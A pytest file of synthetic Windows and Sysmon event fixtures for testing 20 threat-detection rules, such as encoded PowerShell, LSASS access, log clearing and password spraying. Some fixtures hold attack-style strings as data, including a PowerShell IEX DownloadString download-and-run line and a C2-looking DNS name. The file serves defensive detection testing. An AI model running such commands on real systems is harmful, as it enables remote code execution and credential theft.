"""Individual positive, negative, and boundary test fixtures for all 20 detection rules."""

from __future__ import annotations

from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest
from app.collectors import ParseBatchOutput, persist_ingestion_batch
from app.detection import DetectionEngine, evaluate_rule_on_event
from app.normalizers import normalize_raw_record
from sqlalchemy.orm import Session

BASE_TS = datetime(2026, 12, 2, 10, 0, 0, tzinfo=UTC)


def _norm(raw: dict) -> dict:
    evt = normalize_raw_record(raw, data_origin="synthetic")
    d = evt.model_dump()
    return d


def test_all_20_rules_load_valid(db_session: Session, rules_dir: Path) -> None:
    engine = DetectionEngine(rules_dir)
    loaded = engine.load_rules(db_session)
    assert len(loaded) >= 20
    invalid = [r for r in loaded if not r.is_valid]
    assert invalid == [], f"Invalid rules found: {[(r.rule_id, r.validation_error) for r in invalid]}"


@pytest.mark.parametrize(
    ("rule_id", "positive_raw", "negative_raw", "boundary_raw"),
    [
        (
            "th-004-unexpected-privileged-logon",
            {"event_id": 4672, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SubjectUserName": "j.doe", "PrivilegeList": "SeDebugPrivilege"},
            {"event_id": 4672, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SubjectUserName": "SYSTEM", "PrivilegeList": "SeDebugPrivilege"},
            {"event_id": 4672, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SubjectUserName": "j.doe", "PrivilegeList": "SeChangeNotifyPrivilege"},
        ),
        (
            "th-005-local-account-creation",
            {"event_id": 4720, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SubjectUserName": "admin", "TargetUserName": "backdoor"},
            {"event_id": 4726, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SubjectUserName": "admin", "TargetUserName": "olduser"},
            {"event_id": 4688, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "CommandLine": "net.exe user"},
        ),
        (
            "th-006-local-admin-group-add",
            {"event_id": 4732, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetUserName": "Administrators", "MemberName": "backdoor"},
            {"event_id": 4732, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetUserName": "PrintersUsers", "MemberName": "j.doe"},
            {"event_id": 4624, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetUserName": "Administrators"},
        ),
        (
            "th-007-unusual-service-install",
            {"event_id": 4697, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ServiceName": "BadSvc", "ServiceFileName": "C:\\Users\\Public\\svc.exe"},
            {"event_id": 4697, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ServiceName": "GoodSvc", "ServiceFileName": "C:\\Program Files\\Vendor\\svc.exe"},
            {"event_id": 4697, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ServiceName": "CmdSvc", "ServiceFileName": "cmd.exe /c echo ok"},
        ),
        (
            "th-008-unexpected-scheduled-task",
            {"event_id": 4698, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TaskName": "\\Updater", "TaskContent": "<Command>powershell.exe</Command>"},
            {"event_id": 4698, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TaskName": "\\Defrag", "TaskContent": "<Command>C:\\Windows\\System32\\defrag.exe</Command>"},
            {"event_id": 4688, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "NewProcessName": "C:\\Windows\\System32\\schtasks.exe", "CommandLine": "schtasks /query"},
        ),
        (
            "th-009-suspicious-powershell",
            {"event_id": 4104, "source": "PowerShell", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://x')"},
            {"event_id": 4104, "source": "PowerShell", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ScriptBlockText": "Get-ChildItem C:\\Users"},
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "CommandLine": "DownloadString"},
        ),
        (
            "th-010-encoded-powershell",
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -enc SQBFAFgAIABUAGUAcwB0AA=="},
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -Command Get-Date"},
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -enc short"},
        ),
        (
            "th-011-unusual-parent-child",
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ParentImage": "C:\\Windows\\System32\\wbem\\wmiprvse.exe", "Image": "C:\\Windows\\System32\\cmd.exe"},
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\cmd.exe"},
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ParentImage": "C:\\Windows\\System32\\wbem\\wmiprvse.exe", "Image": "C:\\Windows\\System32\\notepad.exe"},
        ),
        (
            "th-012-office-spawning-shell",
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ParentImage": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\cmd.exe"},
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ParentImage": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE", "Image": "C:\\Program Files\\Microsoft Office\\splwow64.exe"},
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\powershell.exe"},
        ),
        (
            "th-013-executable-in-temp-dir",
            {"event_id": 11, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetFilename": "C:\\Users\\Public\\dropper.exe"},
            {"event_id": 11, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetFilename": "C:\\Users\\Public\\notes.txt"},
            {"event_id": 11, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetFilename": "C:\\Program Files\\App\\app.exe"},
        ),
        (
            "th-014-registry-autorun-persistence",
            {"event_id": 13, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetObject": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"},
            {"event_id": 13, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetObject": "HKCU\\Software\\Microsoft\\Notepad\\FontSize"},
            {"event_id": 1, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetObject": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"},
        ),
        (
            "th-015-unusual-dns-queries",
            {"event_id": 22, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "QueryName": "hidden-c2.duckdns.org"},
            {"event_id": 22, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "QueryName": "www.microsoft.com"},
            {"event_id": 22, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "QueryName": "shortlabel.example.com"},
        ),
        (
            "th-016-unexpected-outbound-network",
            {"event_id": 3, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "Image": "C:\\Windows\\System32\\certutil.exe", "DestinationIp": "198.51.100.44", "DestinationPort": 443},
            {"event_id": 3, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "Image": "C:\\Windows\\System32\\certutil.exe", "DestinationIp": "10.10.0.5", "DestinationPort": 443},
            {"event_id": 3, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "Image": "C:\\Program Files\\Chrome\\chrome.exe", "DestinationIp": "198.51.100.44", "DestinationPort": 443},
        ),
        (
            "th-017-sensitive-process-access-lsass",
            {"event_id": 10, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SourceImage": "C:\\Temp\\dump.exe", "TargetImage": "C:\\Windows\\System32\\lsass.exe", "GrantedAccess": "0x1010"},
            {"event_id": 10, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SourceImage": "C:\\Windows\\System32\\svchost.exe", "TargetImage": "C:\\Windows\\System32\\lsass.exe", "GrantedAccess": "0x1010"},
            {"event_id": 10, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SourceImage": "C:\\Temp\\app.exe", "TargetImage": "C:\\Windows\\System32\\lsass.exe", "GrantedAccess": "0x1000"},
        ),
        (
            "th-018-audit-policy-modified",
            {"event_id": 4719, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SubjectUserName": "attacker"},
            {"event_id": 4624, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetUserName": "alice"},
            {"event_id": 4688, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "NewProcessName": "C:\\Windows\\System32\\auditpol.exe", "CommandLine": "auditpol /get /category:*"},
        ),
        (
            "th-019-security-log-cleared",
            {"event_id": 1102, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SubjectUserName": "attacker"},
            {"event_id": 4624, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "TargetUserName": "alice"},
            {"event_id": 4688, "source": "Security", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "CommandLine": "wevtutil qe Security /c:1"},
        ),
        (
            "th-020-process-tampering-indicators",
            {"event_id": 25, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "Image": "C:\\Windows\\System32\\svchost.exe", "Type": "Image is replaced"},
            {"event_id": 8, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SourceImage": "C:\\Windows\\System32\\csrss.exe", "TargetImage": "C:\\Windows\\System32\\svchost.exe"},
            {"event_id": 8, "source": "Sysmon", "hostname": "H1", "timestamp": "2026-12-02T10:00:00Z", "SourceImage": "C:\\Temp\\inj.exe", "TargetImage": "C:\\Windows\\System32\\notepad.exe"},
        ),
    ],
)
def test_single_event_rules_positive_negative_boundary(
    rules_dir: Path,
    rule_id: str,
    positive_raw: dict,
    negative_raw: dict,
    boundary_raw: dict,
) -> None:
    engine = DetectionEngine(rules_dir)
    engine.load_rules()
    rule = engine.rules[rule_id]
    assert rule.is_valid

    # Note: boundary_raw for th-007 is an alternate positive boundary (cmd.exe); others are negative boundary conditions
    hit_pos, _ = evaluate_rule_on_event(rule, _norm(positive_raw))
    hit_neg, _ = evaluate_rule_on_event(rule, _norm(negative_raw))
    hit_bnd, _ = evaluate_rule_on_event(rule, _norm(boundary_raw))

    assert hit_pos is True, f"Expected positive match for {rule_id}"
    assert hit_neg is False, f"Expected negative non-match for {rule_id}"
    if rule_id == "th-007-unusual-service-install":
        assert hit_bnd is True
    else:
        assert hit_bnd is False, f"Expected boundary non-match for {rule_id}"


def test_temporal_rules_01_02_03_positive_negative_and_window_boundary(
    db_session: Session, rules_dir: Path
) -> None:
    engine = DetectionEngine(rules_dir)
    engine.load_rules(db_session)

    # 1. Negative / below-threshold fixture: 2 failed logons (below 3 and 5 thresholds)
    low_events = [
        normalize_raw_record(
            {
                "event_id": 4625,
                "source": "Security",
                "hostname": "HOST-LOW",
                "timestamp": (BASE_TS + timedelta(seconds=i * 10)).isoformat(),
                "TargetUserName": "u1",
                "IpAddress": "198.51.100.1",
            },
            data_origin="synthetic",
        )
        for i in range(2)
    ]
    _, low_orm = persist_ingestion_batch(
        db_session,
        source_type="test",
        source_name="temporal_low",
        data_origin="synthetic",
        parsed=ParseBatchOutput(events=low_events, errors=[], total_records=2),
    )
    res_low = engine.evaluate_events(db_session, low_orm)
    assert res_low["alerts_generated"] == 0

    # 2. Boundary fixture: 5 failed logons spread over 20 minutes (> 300s window) should NOT trigger 300s window
    spread_events = [
        normalize_raw_record(
            {
                "event_id": 4625,
                "source": "Security",
                "hostname": "HOST-SPREAD",
                "timestamp": (BASE_TS + timedelta(minutes=i * 10)).isoformat(),
                "TargetUserName": "u_spread",
                "IpAddress": "198.51.100.2",
            },
            data_origin="synthetic",
        )
        for i in range(5)
    ]
    _, spread_orm = persist_ingestion_batch(
        db_session,
        source_type="test",
        source_name="temporal_spread",
        data_origin="synthetic",
        parsed=ParseBatchOutput(events=spread_events, errors=[], total_records=5),
    )
    res_spread = engine.evaluate_events(db_session, spread_orm)
    assert res_spread["alerts_generated"] == 0

    # 3. Positive fixtures for th-001 (5x 4625 in 60s), th-002 (followed by 4624), and th-003 (3 distinct targets from same IP)
    pos_raw = []
    for i in range(5):
        pos_raw.append(
            {
                "event_id": 4625,
                "source": "Security",
                "hostname": "HOST-POS",
                "timestamp": (BASE_TS + timedelta(seconds=i * 10)).isoformat(),
                "TargetUserName": "victim",
                "IpAddress": "203.0.113.50",
            }
        )
    pos_raw.append(
        {
            "event_id": 4624,
            "source": "Security",
            "hostname": "HOST-POS",
            "timestamp": (BASE_TS + timedelta(seconds=90)).isoformat(),
            "TargetUserName": "victim",
            "IpAddress": "203.0.113.50",
        }
    )
    for idx, user in enumerate(["alice", "bob", "charlie"]):
        pos_raw.append(
            {
                "event_id": 4625,
                "source": "Security",
                "hostname": "HOST-SPRAY",
                "timestamp": (BASE_TS + timedelta(seconds=200 + idx * 10)).isoformat(),
                "TargetUserName": user,
                "IpAddress": "203.0.113.99",
            }
        )
    pos_events = [normalize_raw_record(r, data_origin="synthetic") for r in pos_raw]
    _, pos_orm = persist_ingestion_batch(
        db_session,
        source_type="test",
        source_name="temporal_pos",
        data_origin="synthetic",
        parsed=ParseBatchOutput(events=pos_events, errors=[], total_records=len(pos_events)),
    )
    res_pos = engine.evaluate_events(db_session, pos_orm)
    triggered_ids = {a.rule_id for a in res_pos["alerts"]}
    assert "th-001-repeated-failed-auth" in triggered_ids
    assert "th-002-success-after-failed-auth" in triggered_ids
    assert "th-003-password-spraying" in triggered_ids
